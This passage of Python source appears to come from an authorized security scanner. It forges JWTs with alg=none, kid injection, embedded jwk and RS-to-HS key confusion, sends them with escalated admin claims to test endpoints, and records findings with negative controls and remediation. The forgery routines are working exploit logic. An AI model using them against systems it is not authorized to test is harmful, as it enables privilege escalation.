                variants.append((
                    "jwt_alg_confusion_public_key",
                    "JWT RS->HS Algorithm Confusion (Public Key as "
                    "HMAC Secret) Accepted",
                    _hs256_token({"alg": "HS256", "typ": "JWT"},
                                 escalated, key_bytes)))
        return variants, canary

    async def _probe_alg_none(self, token: str) -> None:
        """Authorized forgery replay: alg=none variants, stripped
        signature, kid traversal/SQLi, embedded jwk, RS->HS confusion.

        VERIFIED only against negative controls on the same endpoint
        and transport (Bearer or ``token`` cookie): either anon +
        garbage-signature requests are rejected (401/403) while the
        forgery returns 200, or the forgery's canary email is echoed
        in the response while both controls show no canary (identity
        endpoints that answer anonymous requests with an empty user
        object). Forged tokens carry escalated claims (role=admin,
        canary email) the operator never held; token material itself
        is never stored in findings.
        """
        decoded = decode_jwt(token)
        if not decoded:
            return
        header, payload, _sig = decoded
        garbage = _hs256_token({"alg": "HS256", "typ": "JWT"}, payload,
                               b"invalid-signature-bytes-000000")
        delay = float(getattr(self._settings, "delay", 0) or 0)
        timeout = aiohttp.ClientTimeout(total=min(self._settings.timeout, 15))
        base_headers = {k: v for k, v in self._build_headers().items()
                        if k.lower() not in ("authorization", "cookie")}
        parsed = urlparse(self._settings.url or "")
        origin = f"{parsed.scheme}://{parsed.netloc}"
        proven: set = set()
        async with aiohttp.ClientSession(trust_env=True, 
            trace_configs=aiohttp_trace_configs(), timeout=timeout,
            connector=lab_connector(),
            cookie_jar=aiohttp.DummyCookieJar(),
        ) as session:
            jwks_keys = await self._fetch_jwks_keys(
                session, origin, base_headers)
            pem_keys = await self._fetch_public_pems(
                session, origin, base_headers)
            variants, canary = self._forgery_variants(
                token, header, payload, jwks_keys, pem_keys)

            async def fetch(endpoint: str, auth: Optional[str],
                            transport: str = "bearer"):
                headers = dict(base_headers)
                if auth and transport == "cookie":
                    headers["Cookie"] = f"token={auth}"
                elif auth:
                    headers["Authorization"] = f"Bearer {auth}"
                if delay:
                    await asyncio.sleep(delay)
                try:
                    async with session.get(
                            endpoint, headers=headers,
                            proxy=self._get_proxy(),
                            allow_redirects=False) as resp:
                        raw = await read_body_capped(resp, 4000)
                        return resp.status, raw.decode(
                            "utf-8", errors="replace")
                except Exception:
                    return 0, ""

            for endpoint in self._candidate_endpoints(payload):
                for transport in ("bearer", "cookie"):
                    base_status, base_body = await fetch(
                        endpoint, None, transport)
                    garb_status, garb_body = await fetch(
                        endpoint, garbage, transport)
                    rejected = base_status in (401, 403) \
                        and garb_status in (401, 403)
                    canary_oracle = bool(canary) \
                        and canary not in base_body \
                        and canary not in garb_body
                    if not rejected and not canary_oracle:
                        continue
                    for check_id, title, forged in variants:
                        if check_id in proven:
                            continue
                        status, body = await fetch(
                            endpoint, forged, transport)
                        if status != 200 or not body.strip():
                            continue
                        if not rejected and canary not in body:
                            continue  # no identity echo: no proof
                        proven.add(check_id)
                        quote = body.strip().splitlines()[0][:200]
                        self._add_finding(Finding(
                            severity=Severity.CRITICAL, category="jwt",
                            title=title,
                            description=(
                                f"{endpoint} ({transport} transport) "
                                + ("rejected unauthenticated and "
                                   "garbage-signature requests but "
                                   if rejected else
                                   "showed no identity to "
                                   "unauthenticated and "
                                   "garbage-signature requests but ")
                                + "accepted a forged token carrying "
                                  "escalated claims (role=admin, "
                                  "canary email) the operator never "
                                  "held."),
                            evidence=quote, url=endpoint,
                            confidence="VERIFIED",
                            remediation=(
                                "Pin the expected algorithm server-side, "
                                "reject alg=none and embedded jwk headers, "
                                "resolve kid only against an allowlisted "
                                "key store (parameterized queries), and "
                                "never use an RSA/EC public key as an HMAC "
                                "secret."),
                            metadata={
                                "cwe": "CWE-347",
                                "check_id": check_id,
                                "proof": _proof(
                                    {"method": "GET", "url": endpoint,
                                     "transport": transport,
                                     "authorization":
                                         "<forged token, redacted>"},
                                    {"status": status,
                                     "body": body[:2000]},
                                    f"baseline={base_status} "
                                    f"garbage={garb_status} forged=200 "
                                    f"transport={transport}",
                                    quote=quote, captured=body),
                                "proof_attached": True,
                                "evidence_quote": quote,
                                "negative_controls": {
                                    "no_token_status": base_status,
                                    "garbage_token_status": garb_status,
                                    "transport": transport,
                                },
                            },
                        ))
